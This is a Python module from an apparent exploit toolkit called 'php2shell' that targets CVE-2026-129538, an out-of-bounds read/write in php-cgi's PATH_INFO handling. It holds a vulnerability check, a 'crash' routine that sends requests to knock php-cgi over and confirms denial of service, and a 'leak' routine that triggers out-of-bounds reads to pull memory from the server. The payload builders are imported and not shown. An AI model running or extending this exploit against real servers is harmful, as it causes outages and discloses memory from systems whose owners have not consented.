"""PathInfoExploit — orchestrates CVE-2026-129538 attacks.

CVE-2026-129538 is an out-of-bounds read/write in php-cgi's
init_request_info() triggered by inconsistent PATH_INFO and
SCRIPT_FILENAME values when cgi.fix_pathinfo is enabled (default).
"""

from __future__ import annotations

import logging
from dataclasses import dataclass

from rich.console import Console

from php2shell.core.pathinfo_payloads import (
    PathInfoPayload,
    build_check_path,
    build_crash_path,
    build_leak_path,
    detect_leaked_memory,
)
from php2shell.core.transport import HTTPTransport

logger = logging.getLogger("php2shell")
console = Console()

CHECK_MARKER = "P2S_pathinfo_check"


@dataclass
class PathInfoStatus:
    vulnerable: bool
    detail: str
    php_version: str | None = None
    crash_detected: bool = False
    memory_leak: list[str] | None = None


class PathInfoExploit:
    """Exploit engine for CVE-2026-129538 (PATH_INFO OOB read/write)."""

    def __init__(
        self,
        target: str,
        transport: HTTPTransport | None = None,
    ):
        self.target = target
        self.transport = transport or HTTPTransport()

    def check(self) -> PathInfoStatus:
        """Non-destructive probe: detect PATH_INFO rewrite behaviour."""
        payload = build_check_path(self.target)
        resp = self._send(payload)

        if resp.status_code == 0:
            return PathInfoStatus(False, f"Connection failed: {resp.output}")

        php_version = self._extract_php_version(resp.headers)

        if resp.status_code >= 500:
            return PathInfoStatus(
                True,
                "Server returned 5xx on PATH_INFO probe — possible crash",
                php_version,
                crash_detected=True,
            )

        leak_indicators = detect_leaked_memory(resp.body)
        if leak_indicators:
            return PathInfoStatus(
                True,
                "Memory leak detected in PATH_INFO response",
                php_version,
                memory_leak=leak_indicators,
            )

        if CHECK_MARKER not in resp.body and resp.success:
            return PathInfoStatus(
                False,
                "PATH_INFO probe returned normally — no OOB detected",
                php_version,
            )

        return PathInfoStatus(
            False,
            f"Not vulnerable (HTTP {resp.status_code})",
            php_version,
        )

    def crash(self) -> PathInfoStatus:
        """Send a request designed to trigger an OOB write and crash php-cgi."""
        payload = build_crash_path(self.target)
        resp = self._send(payload)

        if resp.status_code == 0:
            if "timeout" in resp.output.lower() or "connection" in resp.output.lower():
                return PathInfoStatus(
                    True,
                    "Connection lost — php-cgi likely crashed (DoS confirmed)",
                    crash_detected=True,
                )
            return PathInfoStatus(False, f"Connection failed: {resp.output}")

        php_version = self._extract_php_version(resp.headers)

        if resp.status_code >= 500:
            return PathInfoStatus(
                True,
                f"HTTP {resp.status_code} — php-cgi crash detected (DoS confirmed)",
                php_version,
                crash_detected=True,
            )

        retry = self._send(payload)
        if retry.status_code == 0 or retry.status_code >= 500:
            return PathInfoStatus(
                True,
                "php-cgi crashed on second request — delayed crash confirmed",
                php_version,
                crash_detected=True,
            )

        return PathInfoStatus(
            False,
            f"No crash detected (HTTP {resp.status_code})",
            php_version,
        )

    def leak(self) -> PathInfoStatus:
        """Send a request designed to trigger an OOB read and leak memory."""
        payload = build_leak_path(self.target)
        resp = self._send(payload)

        if resp.status_code == 0:
            return PathInfoStatus(False, f"Connection failed: {resp.output}")

        php_version = self._extract_php_version(resp.headers)

        if resp.status_code >= 500:
            return PathInfoStatus(
                True,
                "Server crashed during leak attempt",
                php_version,
                crash_detected=True,
            )

        indicators = detect_leaked_memory(resp.body)
        if indicators:
            return PathInfoStatus(
                True,
                "Memory disclosure detected via PATH_INFO OOB read",
                php_version,
                memory_leak=indicators,
            )

        return PathInfoStatus(
            False,
            "No memory leak detected in response",
            php_version,
        )

    def _send(self, payload: PathInfoPayload):
        if payload.method == "GET":
            return self.transport.send_get(payload.url)
        return self.transport.send_exploit(payload.url, "", "")

    @staticmethod
    def _extract_php_version(headers: dict[str, str]) -> str | None:
        powered = headers.get("X-Powered-By", "")
        if powered.startswith("PHP/"):
            return powered[4:]
        return None
